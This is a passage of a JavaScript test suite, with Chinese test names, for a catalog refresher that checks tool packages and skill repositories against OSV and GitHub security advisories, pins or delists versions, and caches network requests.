  const dir = temp(t);
  let clock = at - 3600000;
  writeJson(path.join(dir, liveName), { items: [entry], updatedAt: 'start' });
  const runner = refresher({ dir, confDir: dir, store: directory({dir}), now: () => clock,
    discoverFn: async () => { throw Error('注册表离线'); },
    inventory: async () => { throw Error('执行机离线'); },
    collectFn: async (_io, e) => ({ e, facts: { review: [], malicious: [] } }),
  });
  assert.equal(await runner.tick(), undefined);
  clock = at;
  const result = await runner.tick();
  assert.deepEqual(result.failures.map(f => f.id), ['discovery', 'inventory']);
  assert.equal(directory({dir}).current().items[0].updatedAt, new Date(at).toISOString());
});

test('OSV 的数值、文本和 CVSS v3 向量识别高危，忽略已撤销和低危记录', async () => {
  const vulnerabilities = [
    { id: 'high', severity: [{ score: '7.0' }] },
    { id: 'vector', severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H' }] },
    { id: 'text', affected: [{ database_specific: { severity: 'CRITICAL' }}] },
    { id: 'low', severity: [{ score: '3.0' }] },
    { id: 'withdrawn', withdrawn: '2026-12-01', database_specific: { severity: 'HIGH' } },
  ];
  const result = await require('../tools-refresh/collect.js').security({
    get: async () => ({ vulns: vulnerabilities }), gh: async () => [],
  }, { ecosystem: 'npm', name: 'demo' }, '1.0.0');
  assert.deepEqual(result.high, ['high', 'vector', 'text']);
  assert.equal(result.count, 4);
});

test('Skill 锁定提交有高危时降级，干净提交可解锁升级，有公告的候选保留旧提交', async () => {
  const skill = {...entry, kind: 'skill', repo: 'vendor/demo', command: undefined,
    transport: undefined, subdir: '', dirName: 'demo', commit: sha, pin: sha.slice(0, 12)};
  const other = 'b'.repeat(40);
  const commit = id => ({sha: id, commit: {committer: {date: '2026-11-27T00:00:00Z'}}});
  const high = [{id: 'CVE-fixture', database_specific: {severity: 'HIGH'}}];
  let next = sha, affected = sha;
  const io = {now: () => at, get: async (url, opts) => {
    if (url.endsWith('/query')) return {vulns: opts.body.commit === affected ? high : []};
    if (url.endsWith('/SKILL.md')) return '---\nname: demo\ndescription: example\n---';
    assert.fail(url);
  }, gh: async route => {
    if (route === '/repos/vendor/demo') return {id: 1, owner: {login:'vendor'}, license: {spdx_id:'MIT'}};
    if (route.startsWith('/search/issues?')) return {total_count: 0};
    if (route.includes('/releases?')) return [];
    if (route.includes('/commits?')) return [commit(next)];
    if (route.endsWith('/commits/' + sha)) return commit(sha);
    if (route.includes('/git/trees/')) return {tree: [{type:'blob', path:'SKILL.md', size:40}]};
    assert.fail(route);
  }};
  const refresh = async () => vet(skill, await collect(io, skill), at);
  assert.equal((await refresh()).entry.status, 'notRecommended');
  next = other;
  const fixed = await refresh();
  assert.equal(fixed.entry.status, 'listed');
  assert.equal(fixed.entry.commit, other);
  affected = other;
  const held = await refresh();
  assert.equal(held.entry.status, 'listed');
  assert.equal(held.entry.commit, sha);
  assert.match(held.warnings.join(' '), /保留当前锁定提交/);
});

test('刷新已有 Skill 不拿上游原文盖掉目录里的名字、简介和分类；超出扫描上限时保留原锁定提交、归档照样查得出，新条目进待看', async () => {
  const skill = {...entry, kind: 'skill', repo: 'vendor/demo', command: undefined, transport: undefined, args: undefined, subdir: '', dirName: 'demo',
    commit: sha, pin: sha.slice(0, 12), title: '演示', description: '中文简介', cat: 'design', cats: ['design']};
  const other = 'b'.repeat(40);
  const commit = id => ({sha: id, commit: {committer: {date: '2026-11-27T00:00:00Z'}}});
  let tree = [{type: 'blob', path: 'SKILL.md', size: 40}], truncated = false, archived = false, scanned = [];
  const io = {now: () => at, get: async url => {
    if (url.endsWith('/query')) return {vulns: []};
    if (url.endsWith('/SKILL.md')) return '---\nname: upstream-name\ndescription: database query helper written in English\n---';
    if (url.endsWith('.py')) { scanned.push((url.includes('/' + other + '/') ? '新提交 ' : '锁定提交 ') + url.split('/').pop()); return 'print(1)'; }
    assert.fail(url);
  }, gh: async route => {
    if (route === '/repos/vendor/demo') return {id: 1, owner: {login: 'vendor'}, license: {spdx_id: 'MIT'}, archived};
    if (route.startsWith('/search/issues?')) return {total_count: 0};
    if (route.includes('/releases?')) return [];
    if (route.includes('/commits?')) return [commit(other)];
    if (route.endsWith('/commits/' + sha)) return commit(sha);
    if (route.includes('/git/trees/')) return {tree, truncated};
    assert.fail(route);
  }};
  const refresh = async (opts) => vet(opts ? null : skill, await collect(io, skill, opts), at);
  // 正常升到新提交：目录里核过的名字、中文简介、分类原样保留
  const up = await refresh();
  assert.equal(up.entry.commit, other);
  assert.deepEqual([up.entry.name, up.entry.title, up.entry.description, up.entry.cat], ['demo', '演示', '中文简介', 'design']);
  // 新条目才用上游 SKILL.md 的名字和简介
  assert.equal((await collect(io, skill, {existing: false})).e.name, 'upstream-name');
  // 新提交里有一个超过上限的脚本：没扫全，不锁新提交；能扫的照扫
  tree = [...tree, {type: 'blob', path: 'small.py', size: 40}, {type: 'blob', path: 'big.py', size: 400000}];
  scanned = [];
  const held = await refresh();
  assert.equal(held.entry.status, 'listed');
  assert.equal(held.entry.commit, sha);
  assert.match(held.warnings.join(' '), /超出扫描上限，保留当前锁定提交/);
  // 新提交能扫的照扫；留在锁定提交，所以再补扫一遍锁定提交（条目该不该提示只看它）
  assert.deepEqual(scanned, ['新提交 small.py', '锁定提交 small.py']);
  // 目录树被截断、仓库同时归档：以前整条抛错查不到，现在归档照样判出来
  tree = tree.slice(0, 2); truncated = true; archived = true;
  const arch = await refresh();
  assert.equal(arch.entry.status, 'notRecommended');
  assert.match(arch.entry.reason, /归档/);
  assert.equal(arch.entry.commit, sha);
  // 新条目没扫全：进待看，不上架
  archived = false;
  const fresh = await refresh({existing: false});
  assert.equal(fresh.entry, undefined);
  assert.match(fresh.review.join(' '), /没有扫全/);
});
test('旧快照仅因上报版本下架会恢复；锁过的版本仍全局下架，历史最多十个完整版本', async t => {
  const old = { pin: '0.8.0', advisory: 'MAL-2026-18' };
  const legacy = { ...entry, status: 'delisted', reason: '恶意公告 ' + old.advisory, level: '严重·恶意', malicious: [old] };
  const dir = temp(t);
  writeJson(path.join(dir, liveName), { items: [legacy], updatedAt: 'legacy' });
  const store = directory({ dir });
  let summary;
  const result = await refresher({ dir, confDir: dir, store, now: () => at, discoverFn: async () => [],
    collectFn: async (_io, e, { installed }) => {
      assert.deepEqual(installed, [old.pin]);
      return { e, facts: { malicious: [], advisories: [old], review: [] } };
    },
    disable: async (rows, hosts) => {
      for (const e of rows) { assert.equal(e.id, 'demo'); hosts.add('test-node'); }
      return hosts.size;
    },
    notify: async msg => { summary = msg; }
  }).tick();
  const [restored] = store.current().items;
  assert.equal(restored.status, 'listed');
  assert.deepEqual(restored.advisories, [old]);
  assert.match(result.restored[0].reason, /旧版本上报/);
  assert.match(summary, /1 台机器上的旧版本已停用/);
  assert.doesNotMatch(summary, /下架/);

  const proposed = { ...entry, pin: '2.0.0', args: ['-y', 'demo@2.0.0'] };
  const held = judged(proposed, { advisories: [{ ...old, pin: proposed.pin }] }, entry).entry;
  assert.equal(held.status, 'listed');
  assert.equal(held.pin, entry.pin);
  assert.equal(held.pinHistory, undefined);

  let previous = entry;
  for (let i = 1; i <= 12; i++) {
    const pin = '1.0.' + i;
    previous = judged({ ...previous, pin, args: ['-y', 'demo@' + pin] }, {}, previous).entry;
  }
  assert.deepEqual(previous.pinHistory, Array.from({ length: 10 }, (_, i) => '1.0.' + (11 - i)));
  const queried = [];
  const io = { get: async (url, opts) => {
    assert.equal(url, 'https://api.osv.dev/v1/query');
    queried.push(opts.body.version);
    return { vulns: opts.body.version === '1.0.5' ? [{ id: old.advisory }] : [] };
  }, gh: async () => [] };
  const hit = vet(previous, await collect(io, previous), at).entry;
  assert.ok(queried.includes('1.0.5'));
  assert.equal(hit.status, 'delisted');
  assert.equal(hit.level, '严重·恶意');
  assert.deepEqual(hit.malicious, [{ advisory: old.advisory, pin: '1.0.5' }]);

  const skill = { ...entry, kind: 'skill', dirName: 'demo', subdir: '', commit: sha, pin: sha.slice(0, 12) };
  const commit = 'b'.repeat(40);
  const upgraded = judged({ ...skill, commit, pin: commit.slice(0, 12) }, {}, skill).entry;
  assert.deepEqual(upgraded.pinHistory, [sha]);
  assert.equal(judged(upgraded, { malicious: [{ pin: sha, advisory: old.advisory }] }, upgraded).entry.status, 'delisted');
});

test('每轮每项最多查十个上报版本，重启从剩余版本继续', async t => {
  const dir = temp(t);
  writeJson(path.join(dir, liveName), { items: [entry], updatedAt: 'old' });
  const reported = Array.from({ length: 23 }, (_, i) => '0.1.' + i);
  const checked = [];
  let now = at;
  for (let i = 0; i < 3; i++, now += day) {
    await refresher({ dir, confDir: dir, store: directory({ dir }), now: () => now,
      discoverFn: async () => [], inventory: async () => ({ demo: reported }),
      collectFn: async (_io, e, { installed }) => {
        assert.equal(installed.length, 10);
        checked.push(...installed);
        return { e, facts: { malicious: [], review: [] } };
      }
    }).tick();
  }
  assert.equal(new Set(checked.slice(0, 20)).size, 20);
  assert.deepEqual(new Set(checked), new Set(reported));
});

test('刷新中手动下架立即生效，覆盖文件损坏保留下架，恢复后按最新体检状态判', async t => {
  const dir = temp(t), file = path.join(dir, 'tools-catalog-overrides.json');
  writeJson(path.join(dir, liveName), { items: [entry], updatedAt: 'old' });
  let now = at, round = 0;
  const store = directory({ dir, now: () => now });
  const refresh = refresher({ dir, confDir: dir, store, now: () => now, discoverFn: async () => [],
    collectFn: async (_io, e) => {
      if (!round) store.setOverride('catalog-delist', e.id, '等待维护者复核');
      return { e, facts: { review: [], malicious: [], archived: round > 0 } };
    }
  });
  for (const damaged of [null, '{', '[]', '{"demo":{"by":"other"}}', '{}']) {
    if (damaged) fs.writeFileSync(file, damaged);
    await refresh.tick();
    const [item] = directory({ dir }).current().items;
    assert.equal(item.status, 'delisted');
    assert.equal(item.override.reason, '等待维护者复核');
    assert.deepEqual(item.malicious, []);
    round++;
    now += day;
  }
  store.setOverride('catalog-relist', entry.id);
  const [restored] = store.current().items;
  assert.equal(restored.status, 'notRecommended');
  assert.equal(restored.override, undefined);
  assert.match(restored.reason, /归档/);
});

test('没有沙箱节点的候选保留原因；体检未过记规则和原因，三十天内不重抓', async t => {
  const dir = temp(t);
  writeJson(path.join(dir, liveName), { items: [entry], updatedAt: 'old' });
  const candidates = ['wait', 'reject'].map(id => ({ ...entry, id, name: id, args: ['-y', id + '@1.0.0'] }));
  const store = directory({ dir });
  const calls = [];
  let now = at;
  const runner = refresher({ dir, confDir: dir, store, now: () => now,
    discoverFn: async () => candidates,
    collectFn: async (_io, e) => {
      calls.push(e.id);
      return { e, facts: { review: [], malicious: [], archived: e.id === 'reject' } };
    },
    check: async () => now > at ? { ok: true, toolCount: 2 } : null
  });
  const changes = await runner.tick();
  assert.equal(changes.rejected[0].id, 'reject');
  assert.ok(changes.rejected[0].rules.includes('H-ACTIVE'));
  assert.match(changes.rejected[0].reason, /归档/);
  const [waiting] = readJson(path.join(dir, 'tools-refresh-state.json')).pending;
  assert.equal(waiting.reason, '没有可用的沙箱节点');
  assert.deepEqual(waiting.rules, ['H-PROBE']);
  now += 29 * day;
  // 维持候选仓库活跃，单独核对冷却边界。
  for (const e of candidates) e.metrics = { ...entry.metrics, lastCommit: new Date(now).toISOString() };
  assert.deepEqual((await runner.tick()).rejected, []);
  assert.ok(store.current().items.some(e => e.id === 'wait' && e.status === 'listed'));
  assert.equal(calls.filter(id => id === 'reject').length, 1);
  now += day;
  assert.equal((await runner.tick()).rejected[0].id, 'reject');
});


test('真实采集迁移旧 malicious，撤包后仍查公告，未轮到和限流保留、撤销才移除', async t => {
  const dir = temp(t), stateFile = path.join(dir, 'tools-refresh-state.json');
  const pins = Array.from({ length: 11 }, (_, i) => '0.0.' + (11 + i));
  const hits = [pins[0], pins.at(-1)].map((pin, i) => ({ pin, advisory: 'MAL-2026-' + (10 + i) }));
  const legacy = { ...entry, repo: '', status: 'delisted', malicious: hits, reason: '恶意公告', level: '严重·恶意' };
  writeJson(path.join(dir, liveName), { items: [legacy], updatedAt: 'legacy' });
  let now = at, limited = false, withdrawn = false;
  const queried = [];
  const fetchFn = async (url, opts) => {
    const { hostname, pathname } = new URL(url);
    if (hostname === 'registry.npmjs.org') return Response.json({
      versions: { '1.0.0': { bin: 'index.js', license: 'MIT' } }, time: { '1.0.0': entry.pinPublished }
    });
    if (hostname === 'api.npmjs.org') return Response.json({ downloads: 100 });
    if (pathname === '/advisories') return Response.json([]);
    assert.equal(hostname, 'api.osv.dev');
    const { version, package: pkg } = JSON.parse(opts.body);
    assert.deepEqual(pkg, { name: 'demo', ecosystem: 'npm' });
    queried.push(version);
    if (limited && version === pins.at(-1)) return new Response(null, { status: 429 });
    return Response.json({ vulns: hits.filter(h => h.pin === version).map(h => ({
      id: h.advisory, ...(withdrawn && { withdrawn: '2026-12-09' })
    })) });
  };
  const store = directory({ dir });
  const round = () => refresher({ dir, confDir: dir, store, now: () => now, fetchFn, wait: async () => {},
    discoverFn: async () => [], inventory: async () => ({ demo: pins }) }).tick();
  const diff = await round();
  let row = store.current().items[0];
  assert.equal(row.status, 'listed');
  assert.match(diff.restored[0].reason, /旧版本上报/);
  assert.deepEqual(row.malicious, []);
  assert.deepEqual(new Set(row.advisories), new Set(hits));
  assert.ok(queried.includes(pins[0]) && !queried.includes(pins.at(-1)));
  const cursor = readJson(stateFile).reportCursors;
  assert.equal(cursor.demo, pins[9]);
  now += day;
  limited = true;
  assert.match((await round()).failures[0].reason, /限流/);
  assert.deepEqual(readJson(stateFile).reportCursors, cursor);
  assert.deepEqual(new Set(store.current().items[0].advisories), new Set(hits));
  assert.equal(readJson(stateFile).reportPending.demo[0], pins.at(-1));
  now += day;
  limited = false;
  withdrawn = true;
  queried.length = 0;
  await round();
  row = store.current().items[0];
  assert.equal(row.status, 'listed');
  assert.equal(row.advisories, undefined);
  assert.equal(queried.filter(pin => pins.includes(pin))[0], pins.at(-1));
});

test('上报的 PyPI 旧版不在登记处，仍按包名版本核实；公告查询失败保留原记录', async () => {
  const old = { pin: '0.8.0', advisory: 'GHSA-ab12-ab12-ab12' };
  const source = { ...entry, command: 'uvx', args: ['demo==1.0.0'], advisories: [old] };
  const io = { get: async url => url.includes('osv.dev') ? {} : null, gh: async () => [] };
  let fail = true;
  const reportIO = { get: async (url, { body }) => {
    assert.equal(url, 'https://api.osv.dev/v1/query');
    assert.deepEqual(body, { package: { name: 'demo', ecosystem: 'PyPI' }, version: old.pin });
    return { vulns: [{ id: 'MAL-2026-8' }] };
  }, gh: async () => {
    if (fail) throw Error('HTTP 503');
    return [{ ghsa_id: old.advisory, type: 'malware' }];
  } };
  const run = async () => (await collect(io, source, { installed: [old.pin], reportIO })).facts;
  assert.deepEqual((await run()).advisories, [old]);
  fail = false;
  assert.deepEqual((await run()).advisories, [{ pin: old.pin, advisory: 'MAL-2026-8' }, old]);
});

test('同一批假提交号重复上报，404 和明确的 422 负缓存三十天，限额仅计上报网络请求', async t => {
  const dir = temp(t), missing = ['b'.repeat(40), 'c'.repeat(40)];
  const skill = { ...entry, kind: 'skill', commit: sha, dirName: 'demo', subdir: '', pin: sha.slice(0, 12),
    command: undefined, args: undefined, transport: undefined };
  let now = at;
  const conf = path.join(dir, 'conf');
  const { nodes } = require('../flow.js')({ HOME: dir, CONF_DIR: conf }, {
    noTimers: true, now: () => now, toolsFetch: () => assert.fail('POST 不应联网')
  });
  writeJson(path.join(conf, 'flow', liveName), { items: [skill], updatedAt: 'old' });
  const name = 'reporter';
  await nodes.register({ action: 'add', name });
  const requests = [];
  const fetchFn = async url => {
    if (url.includes('osv.dev')) return Response.json({ vulns: [{ id: 'MAL-2026-9' }] });
    const pin = url.split('/').at(-1);
    requests.push(pin);
    return pin === missing[0] ? new Response(null, { status: 404 }) :
      Response.json({ message: 'No commit found for SHA: ' + pin }, { status: 422 });
  };
  const round = async (allowance = 2) => {
    const io = network({ dir, now: () => now, fetchFn, github: { request: fetchFn, budget: 10 }, wait: async () => {} });
    await nodes.handle(name, '/node/tools-inventory', { v: 1, items: missing.map(pin => ({ id: skill.id, pin })) });
    const installed = nodes.catalogInventory(name).map(row => row.pin);
    assert.deepEqual(installed, missing);
    return (await collect(io, skill, { installed, reportIO: io.slice(allowance, { allHosts: true }) })).facts;
  };
  assert.equal((await round()).reportFailure, undefined);
  assert.deepEqual(requests, missing);
  now += 29 * day;
  assert.equal((await round(0)).reportFailure, undefined);
  assert.deepEqual(requests, missing);
  now += day;
  const limited = await round(1);
  assert.match(limited.reportFailure, /额度用完/);
  assert.deepEqual(limited.reportRetry, missing.slice(1));
  assert.deepEqual(requests, [...missing, missing[0]]);
});

test('仅锁定版本太新的候选七天后重试；发现已收录的注册表 id 不记拒绝和冷却', async t => {
  const dir = temp(t), stateFile = path.join(dir, 'tools-refresh-state.json');
  const { digest } = require('../tools-refresh/network.js');
  const names = ['unknown.example/demo', 'io.github.vendor/inactive'];
  const registered = names.map(name => 'registry-' + digest(name).slice(0, 20));
  writeJson(path.join(dir, liveName), { items: registered.map(id => ({ ...entry, repo: '', id })), updatedAt: 'old' });
  const young = { ...entry, repo: '', id: 'young', name: 'young', pinPublished: new Date(at).toISOString(), args: ['-y', 'young@1.0.0'] };
  let now = at;
  const store = directory({ dir });
  const round = () => refresher({ dir, confDir: dir, store, now: () => now,
    discoverFn: async (_io, state, review, failures, reject, existing) => {
      registryEntry({ name: names[0] }, review, reject, existing);
      registryEntry({ server: { name: names[1] }, _meta: { 'io.modelcontextprotocol.registry/official': { status: 'inactive' } } }, review, reject, existing);
      state.done = true;
      return now === at ? [young] : [];
    }, wait: async () => {}, fetchFn: async (url, opts) => {
      const { hostname } = new URL(url);
      if (hostname === 'registry.npmjs.org') return Response.json({ versions: { '1.0.0': { bin: 'index.js', license: 'MIT' } },
        time: { '1.0.0': young.pinPublished } });
      if (hostname === 'api.osv.dev') return Response.json({});
      if (hostname === 'api.github.com') return Response.json([]);
      if (hostname === 'api.npmjs.org') return Response.json({ downloads: 500 });
      assert.fail('意外请求 ' + url);
    }, check: async () => ({ ok: true, toolCount: 1 }) }).tick();
  const changes = await round();
  assert.deepEqual(changes.rejected.map(r => r.id), ['young']);
  assert.ok(changes.rejected[0].rules.includes('H-AGE'));
  assert.deepEqual(readJson(stateFile).rejected, { young: at + 7 * day });
  assert.ok(!changes.review.some(row => names.includes(row.id)));
  now += 7 * day;
  assert.deepEqual((await round()).added.map(row => row.id), ['young']);
});

test('L1-14 tools-refresh 缓存按小时粒度命中、TTL 过期与条目上限淘汰，跨小时刷新新数据', async (t) => {
  const dir = temp(t);
  let clock = Date.UTC(2026, 11, 18, 10, 15, 30, 123); // 10:15:30.123
  let ghHits = 0, version = 1;
  const seenUrls = [];
  const fetchFn = async (url) => {
    ghHits++;
    const u = String(url);
    seenUrls.push(u);
    if (u.endsWith('/repos/org/skill')) {
      return Response.json({ id: 101, private: false, archived: false, created_at: '2025-01-01T00:00:00Z', owner: { login: 'org' }, license: { spdx_id: 'MIT' }, default_branch: 'main', stargazers_count: 10 });
    }
    if (u.includes('/commits?per_page=1&until=')) {
      return Response.json([{ sha: 'a'.repeat(40), commit: { committer: { date: '2026-10-01T00:00:00Z' } } }]);
    }
    if (u.includes('/commits?since=')) {
      return Response.json([{ sha: 'b'.repeat(40), commit: { committer: { date: '2026-12-01T00:00:00Z' } }, author: { login: 'org' } }]);
    }
    if (u.includes('/commits?per_page=1')) {
      return Response.json([{ sha: 'b'.repeat(40), commit: { committer: { date: '2026-12-01T00:00:00Z' } } }]);
    }
    if (u.includes('/releases')) return Response.json([]);
    if (u.includes('/search/issues')) return Response.json({ total_count: 0 });
    if (u.includes('/git/trees/')) return Response.json({ tree: [{ path: 'SKILL.md', type: 'blob', size: 32 }] });
    if (u.includes('raw.githubusercontent.com')) return new Response('---\nname: demo\ndescription: demo\n---\n');
    if (u.includes('osv.dev')) return Response.json({ vulns: [] });
    return Response.json({ ok: true, version });
  };

  // 正例 1：通过 collect() 真实刷新，同一小时内毫秒不同（10:15:30.123 vs 10:45:00.999）重复刷新命中缓存，不重发网络请求
  const ioCollect = network({ dir: path.join(dir, 'collect'), now: () => clock, fetchFn, github: { budget: 100, request: fetchFn, authenticated: false }, wait: async () => {}, maxCacheEntries: 50 });
  const srcEntry = { id: 'org-skill', name: 'org-skill', kind: 'skill', repo: 'org/skill', commit: 'a'.repeat(40), pin: 'aaaaaaaaaaaa', status: 'listed', flags: [], metrics: {} };
  await collect(ioCollect, srcEntry, { existing: true });
  const hitsAfterFirst = ghHits;
  assert.ok(hitsAfterFirst > 0);
  const timeUrls = seenUrls.filter((u) => u.includes('since=') || u.includes('until='));
  assert.ok(timeUrls.length >= 1 && timeUrls.every((u) => /T\d\d:00:00Z/.test(u)), 'collect 拼出的时间参数应截到整小时');
  clock = Date.UTC(2026, 11, 18, 10, 45, 0, 999); // 同一小时不同毫秒
  await collect(ioCollect, srcEntry, { existing: true });
  assert.equal(ghHits, hitsAfterFirst, '同一小时内重复 collect 应完全命中缓存');

  // 反例：跨过小时边界（11:05:00）后 collect 时间缓存键变化，重新请求
  clock = Date.UTC(2026, 11, 18, 11, 5, 0, 0);
  await collect(ioCollect, srcEntry, { existing: true });
  assert.ok(ghHits > hitsAfterFirst, '跨小时后带时间参数的请求应重新拉取');

  // 正例 2：缓存条目上限淘汰（maxCacheEntries=3）与 TTL 到期清理
  const io = network({ dir, now: () => clock, fetchFn, github: { budget: 100, request: fetchFn, authenticated: false }, wait: async () => {}, maxCacheEntries: 3 });
  version = 2;
  const fresh = await io.get('https://example.invalid/item?h=11');
  assert.equal(fresh.version, 2);
  for (let i = 0; i < 6; i++) {
    clock += 1000;
    await io.get('https://example.invalid/k/' + i, { ttl: 60000 });
  }
  const cacheDir = path.join(dir, 'tools-refresh-cache');
  assert.ok(fs.readdirSync(cacheDir).length <= 3, '缓存文件数不应超过上限 3');
  assert.ok(io.cacheSize() <= 3);
  clock += 120000; // 超过 ttl=60000
  io.pruneCache(clock);
  assert.equal(io.cacheSize(), 0, '到期条目应全部清理');
  assert.equal(fs.readdirSync(cacheDir).length, 0);
});
